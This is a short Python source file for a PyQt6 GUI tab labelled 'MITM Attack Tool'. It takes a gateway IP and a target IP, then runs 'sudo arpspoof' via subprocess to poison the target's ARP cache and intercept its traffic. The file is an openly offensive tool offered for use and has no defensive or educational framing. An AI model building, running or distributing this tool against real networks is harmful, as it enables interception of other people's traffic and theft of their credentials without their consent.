import subprocess
from PyQt6.QtWidgets import (
    QWidget, QVBoxLayout, QLabel, QPushButton, QLineEdit, QTextEdit
)
from PyQt6.QtGui import QFont
import platform

class MITMTab(QWidget):
    def __init__(self):
        super().__init__()

        self.layout = QVBoxLayout()
        self.setLayout(self.layout)

        self.title = QLabel(" MITM Attack Tool (Linux Only)")
        self.title.setFont(QFont("Courier", 16))
        self.title.setStyleSheet("color: #00FF00;")
        self.layout.addWidget(self.title)

        self.gateway_input = QLineEdit()
        self.gateway_input.setPlaceholderText("Enter Gateway IP")
        self.layout.addWidget(self.gateway_input)

        self.target_input = QLineEdit()
        self.target_input.setPlaceholderText("Enter Target IP")
        self.layout.addWidget(self.target_input)

        self.output_box = QTextEdit()
        self.output_box.setReadOnly(True)
        self.output_box.setStyleSheet("color: lime; background-color: black; font-family: Courier;")
        self.layout.addWidget(self.output_box)

        self.start_btn = QPushButton("▶ Start MITM")
        self.start_btn.clicked.connect(self.start_mitm)
        self.layout.addWidget(self.start_btn)

    def start_mitm(self):
        if platform.system() != "Linux":
            self.output_box.append(" MITM works only on Linux.")
            return

        gateway = self.gateway_input.text().strip()
        target = self.target_input.text().strip()

        if not gateway or not target:
            self.output_box.append(" Please enter both gateway and target IPs.")
            return

        self.output_box.append(f" Launching MITM between {gateway} and {target}...")
        try:
            cmd = f"sudo arpspoof -t {target} {gateway}"
            self.output_box.append(f"Running: {cmd}")
            subprocess.Popen(cmd.split(), stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)
            self.output_box.append(" MITM started (check terminal or Wireshark)")
        except Exception as e:
            self.output_box.append(f" Error: {str(e)}")
